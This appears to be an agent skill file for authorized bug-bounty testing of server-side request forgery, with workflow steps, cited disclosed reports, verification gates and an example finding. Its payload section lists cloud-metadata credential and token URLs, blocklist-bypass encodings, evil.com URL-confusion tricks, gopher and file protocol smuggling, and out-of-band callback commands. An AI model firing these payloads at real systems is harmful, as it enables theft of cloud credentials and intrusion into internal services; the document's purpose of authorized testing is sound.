---
name: hunt-ssrf
description: "Use when an endpoint accepts a URL, URI, webhook, image/link preview, PDF/screenshot renderer, or import path (`?url=`, `?uri=`, `?endpoint=`, `?webhook=`, `?src=`, `?fetch=`) that causes the server to make outbound HTTP/DNS/socket requests."
sources: github, hackerone_public, portswigger_research, binarysecurity_research
report_count: 34
---

# Hunt SSRF — Server-Side Request Forgery

## Objective
Identify and prove Blind and Full-Read Server-Side Request Forgery (SSRF) vulnerabilities that allow an attacker to force the server to contact internal services, cloud metadata endpoints, or attacker-controlled listeners.

## When To Use
- **Use when:**
  - Endpoints accept URLs/URIs for link previews, webhooks, PDF/screenshot rendering, file/feed imports, or proxying (`/api/*/preview`, `/fetch`, `/import`, `/webhook`, `/proxy`, `/render`, `?url=`, `?uri=`, `?endpoint=`, `?src=`, `?feed=`, `?fetch=`).
  - Client-side JS or server templates embed user-supplied URLs inside server-rendered headless browsers (Puppeteer, PhantomJS, wkhtmltopdf).
  - Target runs on cloud infrastructure (AWS IMDS, GCP metadata, Azure IMDS) or Kubernetes/microservice clusters.
- **Do NOT use when:**
  - Server-side URL fetch is triggered specifically via XML `<!ENTITY>` external DTD parsing (use `hunt-xxe`).
  - Only client-side browser redirect occurs without any server-initiated outbound request (use `hunt-open-redirect`).

## Workflow Steps

### 1. Parameter Mapping & OOB Isolation
1. **Map all URL-accepting inputs** across REST/GraphQL/webhook/import/PDF endpoints and JS bundles (`fetch(userInput)`, `axios.get(params.url)`).
2. **Generate a unique OOB payload per candidate parameter** (Burp Collaborator, `interactsh-client`, or canarytoken). Do NOT batch multiple candidate fields with one payload; isolate one parameter per request and run negative controls so callback attribution is unambiguous.
   ```bash
   curl -s "https://target.com/api/preview?url=https://YOUR_ID.oast.pro"
   curl -s "https://target.com/api/fetch" -H "Content-Type: application/json" -d '{"url":"https://YOUR_ID.oast.pro"}'
   ```
3. **Establish Blind vs. Full-Read:** Fetch a known public body (`https://example.com/`) to see if upstream response body is returned (Full-Read) vs. callback-only (Blind).

### 2. Cloud Metadata, Internal Services & Bypass Payloads
- **Cloud metadata:**
  - AWS IMDSv1: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, `http://169.254.169.254/latest/user-data`, ECS `http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}`
  - GCP: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` (requires `Metadata-Flavor: Google` or server-added header)
  - Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (requires `Metadata: true`)
  - Kubernetes SA: `file:///var/run/secrets/kubernetes.io/serviceaccount/token`
- **Localhost / internal ports:** `127.0.0.1:6443` (K8s), `127.0.0.1:10250` (kubelet), `127.0.0.1:2379` (etcd), `127.0.0.1:6379` (Redis), `127.0.0.1:9200` (Elasticsearch), `127.0.0.1:8500` (Consul).
- **Blocklist & parser bypasses:**
  - IPv6/encoding: `http://[::1]/`, `http://[::ffff:127.0.0.1]/`, `http://[::ffff:169.254.169.254]/`, `http://2130706433/`, `http://0x7f000001/`, `http://0177.0.0.1/`, `http://127.1/`, `http://0/`
  - DNS rebinding / nip.io: `http://localtest.me/`, `http://127.0.0.1.nip.io/`, 0-TTL DNS rebinding
  - URL confusion: `http://evil.com@127.0.0.1/`, `http://127.0.0.1#evil.com`, `http://evil.com\.127.0.0.1/`
  - Redirect-based SSRF: `301/302 Location: http://169.254.169.254/latest/meta-data/`
  - App-layer decode & path confusion: base64 in path (`/proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js`), double-URL-encode (`http%253A%252F%252F169.254.169.254%252F`), semicolon path confusion (`GET /;/;/resource/md/get/url?url=...`)
  - Protocol smuggling: `file:///etc/passwd`, `dict://127.0.0.1:6379/`, `gopher://127.0.0.1:6379/...`, `sftp://`, `ldap://`
- **Headless browser / PDF SSRF:** Inject `<iframe src="http://169.254.169.254/...">` or JS `fetch()` -> DNS/HTTP exfil.
- **Source grep:** `grep -rE "(fetch|curl|urllib|requests\.get|http\.get|axios\.get)\s*\(" --include="*.py" --include="*.js" --include="*.go"`

### 3. Disclosed Report Citations & Chains
- HackerOne Analytics PDF (`H1 #2262382`, $25k) -> AWS IMDSv1; Shopify Exchange (`H1 #341876`, $25k) -> GCP metadata; Concrete CMS (`H1 #1369312`) -> DNS rebinding; Yahoo Mail ($15k) -> `gopher://` Redis RCE; Reddit Matrix (`H1 #1960765`, $6k) -> link-preview internal port scan; Azure DevOps ($15k) -> Service Hooks + DNS rebinding + CRLF `Metadata: true`.
- **Chains:** `cloud-iam-deep` (IMDS token -> IAM escalation), `hunt-llm-ai` (`fetch_url` SSRF), `hunt-rce` (`gopher://` Redis), `hunt-cloud-misconfig`, `security-arsenal`.

## Verification (System One)
1. **OOB-Or-It-Didn't-Happen Gate:** Blind SSRF claims REQUIRE a confirmed DNS lookup or HTTP callback to a unique, single-parameter OOB listener from the target's egress IP.
2. **What is NOT confirmation:** Target echoing your URL in an error message (`"The Web application at http://evil.example could not be found"`), status-code differences alone, or parser DNS-lookup delays without an actual HTTP/OOB callback.
3. **Full-Read vs. Blind:** Blind DNS-only SSRF is on the Never-Submit list standalone; prove internal service reachability, distinct link-local response (e.g. `401` from `169.254.169.254`), or returned internal response body.
4. **No finding from this skill is reported as confirmed until it also passes the `triage-validation` 7-Question Gate.**

## Boundaries
- **Authorized scope only:** Test only in-scope targets.
- **Non-destructive internal probes:** Never modify internal Redis/K8s/etcd state (`FLUSHALL`, writing crons/SSH keys) or exfiltrate bulk production secrets; prove reachability with bounded read-only metadata/health responses.

<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Collects URL/webhook/PDF/import/avatar-fetch parameters via `gf ssrf` and API/JS analysis.
- **test-agent:** Tests unique Collaborator/interactsh OOB callbacks, IP-obfuscation bypasses (`2130706433`, `0177.0.0.1`, `[::ffff:127.0.0.1]`), redirect-chain SSRF, and cloud IMDS/internal port probes.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output
```markdown
## Confirmed Finding: Full-Read SSRF via Redirect Chain in `/api/v1/preview`
- **Type:** Server-Side Request Forgery (Full-Read via 302 Redirect)
- **Endpoint/Target:** `POST https://api.target.local/api/v1/preview` (`url` parameter)
- **Evidence:** Parameter `url` alone triggered an isolated OOB HTTP hit from target egress IP `203.0.113.10` (`target`/`apiUrl` negative controls produced 0 hits). Redirecting to `http://127.0.0.1:8080/internal-health` returned the internal service JSON body in the API response.
- **Severity:** High (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`)
- **Reproduction steps:**
  1. Send `POST /api/v1/preview` with `{"url":"https://oob-isolated-1.collab.local/hit"}` and verify OOB callback.
  2. Host a 302 redirect to the authorized internal health endpoint and observe its response body reflected in `/api/v1/preview`.
```
